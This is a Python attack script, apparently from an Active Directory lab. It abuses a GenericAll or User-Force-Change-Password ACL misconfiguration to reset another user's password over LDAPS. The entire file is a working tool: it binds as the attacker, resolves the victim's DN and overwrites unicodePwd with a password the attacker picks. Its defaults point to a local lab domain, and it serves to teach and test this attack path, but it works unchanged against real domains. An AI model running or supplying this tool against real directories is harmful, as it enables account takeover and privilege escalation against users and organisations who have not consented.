#!/usr/bin/env python3
"""Reset another account's password over LDAP, the way an ACL misconfiguration
(GenericAll / User-Force-Change-Password) is abused.

unicodePwd can only be written over an encrypted channel, so this tool always
uses LDAPS (Samba presents a self-signed certificate during provisioning).

The write only succeeds if the authenticated attacker actually holds the
required right on the target object - that is the point of the lab.
"""

from __future__ import annotations

import argparse
import sys

import ldap3

import adlib


def resolve_dn(conn, base: str, sam: str) -> str | None:
    entry = adlib.first(conn, base, f"(sAMAccountName={sam})", ["distinguishedName"])
    if entry is None:
        return None
    return adlib.attr(entry, "distinguishedName")


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--domain", default="LAB")
    ap.add_argument("--user", required=True, help="attacker account (must hold the right)")
    ap.add_argument("--password", required=True, help="attacker password")
    ap.add_argument("--target", required=True, help="sAMAccountName of the victim")
    ap.add_argument("--new-password", required=True)
    ap.add_argument("--base", default="DC=lab,DC=local")
    args = ap.parse_args()

    try:
        conn = adlib.connect_ldaps(args.host, args.domain, args.user, args.password)
    except Exception as exc:  # noqa: BLE001
        print(f"[!] LDAPS bind failed: {exc}", file=sys.stderr)
        return 2

    try:
        dn = resolve_dn(conn, args.base, args.target)
        if not dn:
            print(f"[!] target {args.target} not found", file=sys.stderr)
            return 1
        print(f"[*] attacker  : {args.domain}\\{args.user}")
        print(f"[*] target DN : {dn}")

        encoded = ('"%s"' % args.new_password).encode("utf-16-le")
        conn.modify(dn, {"unicodePwd": [(ldap3.MODIFY_REPLACE, [encoded])]})
        result = conn.result
        print(f"[*] LDAP result: {result.get('result')} {result.get('description')}")
        if result.get("result") == 0:
            print(f"[+] password for {args.target} reset to the requested value")
            return 0
        print(f"[!] reset refused: {result.get('message', '')}", file=sys.stderr)
        return 1
    finally:
        conn.unbind()


if __name__ == "__main__":
    raise SystemExit(main())
